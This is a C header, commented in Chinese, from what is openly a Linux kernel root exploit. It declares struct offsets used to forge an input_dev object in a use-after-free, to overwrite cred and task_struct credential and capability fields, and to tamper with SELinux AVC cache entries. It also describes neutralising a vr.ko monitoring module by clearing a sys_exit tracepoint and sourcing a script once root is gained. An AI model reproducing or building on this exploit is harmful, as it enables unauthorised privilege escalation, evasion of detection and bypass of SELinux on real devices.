#ifndef KERNEL_OFFSETS_H
#define KERNEL_OFFSETS_H

#include <stdbool.h>
#include <stdint.h>

/*
 * violin 6.18.21-abogki553682993 的默认偏移。运行期以
 * kernel_offsets_load_from_sh() 为准：它从传入的 .sh 里取出第一段 {...} JSON，
 * 按键覆盖下面的变量；键名就是变量名，也接受去掉 OFF_ 前缀的小写别名
 * （如 task_cred）。JSON 里没出现的键保留默认值。
 *
 * 同一个路径同时也是拿 root 后要 source 的脚本（g_root_script_path）。
 */

/* UAF 伪造 struct input_dev 时用到的字段偏移（buf 会整块占住 kmalloc-2k） */
extern uint32_t OFF_EVBIT;
extern uint32_t OFF_SWBIT;
extern uint32_t OFF_SW;
extern uint32_t OFF_NUM_VALS;
extern uint32_t OFF_MAX_VALS;
extern uint32_t OFF_VALS;
extern uint32_t OFF_INHIBITED;

/* struct cred（sgid/egid 按 8 字节写，会连带 euid/fsuid，见 xr99491.c） */
extern uint32_t OFF_CRED_SGID;
extern uint32_t OFF_CRED_EGID;
extern uint32_t OFF_CRED_CAP_PERMITTED;
extern uint32_t OFF_CRED_CAP_EFFECTIVE;
extern uint32_t OFF_CRED_CAP_BSET;
extern uint32_t OFF_CRED_CAP_INHERITABLE;
extern uint32_t OFF_CRED_CAP_AMBIENT;

/* task_struct */
extern uint32_t OFF_TASK_CRED;

/*
 * vr.ko 中和：清 __tracepoint_sys_exit->funcs。
 *   LINK_TRACE_SYS_EXIT   = __tracepoint_sys_exit 的链接期地址，0 = 未配置，
 *                           此时检测到 vr 也只会跳过（slide 仍由 LINK_KSYS_WRITE_LR 反推）。
 *   OFF_TRACEPOINT_FUNCS  = struct tracepoint.funcs 偏移，6.18 = 0x38，
 *                           6.6 / 6.12 = 0x48，换内核必须用 JSON 覆盖。
 */
extern uint64_t LINK_TRACE_SYS_EXIT;
extern uint32_t OFF_TRACEPOINT_FUNCS;

/*
 * SELinux AVC：
 *   OFF_AVC_SLOTS  = selinux_avc.avc_cache.slots（hash 槽数组起点）
 *   OFF_NODE_LIST  = avc_node.list（槽里存的是 node + OFF_NODE_LIST）
 *   OFF_NODE_FLAGS = avc_node.ae.avd.flags
 *   OFF_AVD_FLAGS  = av_decision.flags（avc_denied 探针拿到的 avd 指针用）
 *
 * 换内核 layout 时 OFF_NODE_FLAGS / OFF_AVD_FLAGS 要一起核对。
 */
extern uint32_t OFF_AVC_SLOTS;
extern uint32_t OFF_NODE_LIST;
extern uint32_t OFF_NODE_FLAGS;
extern uint32_t OFF_AVD_FLAGS;

/*
 * 6.18 的 hash+slide 兜底用；5.10~6.12 优先 avc_lookup，不需要这些。
 * 非 6.18 内核若要强制走 hash 兜底，JSON 必须同时给出
 * ALLOW_SLIDE_AVC=1（也接受小写 allow_slide_avc）、LINK_KSYS_WRITE_LR
 * 和 LINK_SELINUX_AVC，才会置位 g_link_slide_configured。
 */
extern uint64_t LINK_KSYS_WRITE_LR;
extern uint64_t LINK_SELINUX_AVC;
extern bool g_link_slide_configured;

bool kernel_offsets_load_from_json(const char *json_text);
bool kernel_offsets_load_from_sh(const char *sh_path);

#endif /* KERNEL_OFFSETS_H */
